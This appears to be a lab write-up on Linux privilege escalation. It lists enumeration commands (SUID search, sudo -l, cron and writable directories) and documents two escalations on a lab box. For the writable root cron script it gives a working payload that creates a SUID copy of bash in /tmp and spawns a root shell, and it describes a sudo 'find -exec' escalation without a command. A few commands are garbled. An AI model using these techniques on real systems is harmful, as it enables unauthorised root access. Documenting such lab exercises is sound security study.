# Enumeration

Manual enumeration before any exploitations. 

**Commands ran**

To check user

`id; sudo -l`

SUID binaries

`find / -perm -4000 -type f 2>/dev/null`

Cron jobs

`ls -la /etc/cron.d/`

# World-writable directories

`find /opt /usr/local /etc -writable -type d 2>/dev/null`

# Check lab-specific paths
```
ls -la /opt/lab/bin/
cat /etc/profile.d/lab-path.sh
ls -ld /etc/update-motd.d/
```


<img width="889" height="320" alt="image" src="https://github.com/user-attachments/assets/901404d7-184e-4d11-a137-5f342f516502" />

# V1 = Writable Cron Script (backup.sh)

Vulnerability: World-Writable script executed by root cron

## Steps

1. Overwrite `backup.sh` with a payload that copies `/bin/bash` and sets the SUID bit:

```
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

2. Wait for the cron to fire, then verify with this: 


` ls `la /tmp/rootshell`

Spawn the root shell and then continue to spawn the root shell:

`/tmp/rootshell -p`
`id`

<img width="811" height="94" alt="image" src="https://github.com/user-attachments/assets/842d1903-c0d5-43a9-83e7-d583e28c100c" />

# V2 Sudo Wildcard

## Vulnerability

Sudo rule allows arbitrary command execution via `find -exec`

Steps

List the tools directory to find a valid path

`ls /opt/lab/tools/`

Use `find -exec` tp spawn the root shell


Keep checking every minute with `ls -la /tmp/rootshell` to check the timestamp to run


<img width="596" height="88" alt="image" src="https://github.com/user-attachments/assets/8a7766a3-f872-437a-9852-a2882f0598bf" />








